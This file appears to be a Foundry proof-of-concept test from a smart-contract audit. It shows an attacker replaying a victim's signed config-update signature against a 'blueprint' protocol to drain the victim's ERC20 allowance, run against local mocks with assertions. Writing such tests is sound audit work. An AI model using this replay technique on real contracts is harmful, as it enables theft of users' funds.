// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_11_L01_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address attacker = makeAddr("attacker");

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // victim funds and approves protocol (normal use)
        mockToken.mint(victim, 2000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // victim creates a paid agent
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://app.crestal.network", address(mockToken)
        );

        // worker picks up the request so config update is allowed
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);

        // victim legitimately updates config via signature
        string memory cfg = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, cfg, sig);

        uint256 victimBefore = mockToken.balanceOf(victim);
        assertTrue(victimBefore < 2000e18 - 100e18, "legit update did not charge");

        // attacker replays the same signature until allowance is drained
        vm.startPrank(attacker);
        uint256 i = 0;
        while (mockToken.allowance(victim, address(blueprint)) >= 100e18 && i < 50) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, cfg, sig);
            i++;
        }
        vm.stopPrank();

        assertGt(i, 5, "replay loop did not run");
        assertEq(mockToken.allowance(victim, address(blueprint)), 0, "allowance not drained");
        // victim lost 1000e18 total to replays (10 extra charges of 100e18)
        assertEq(victimBefore - mockToken.balanceOf(victim), 1000e18, "unexpected drain");
    }
}
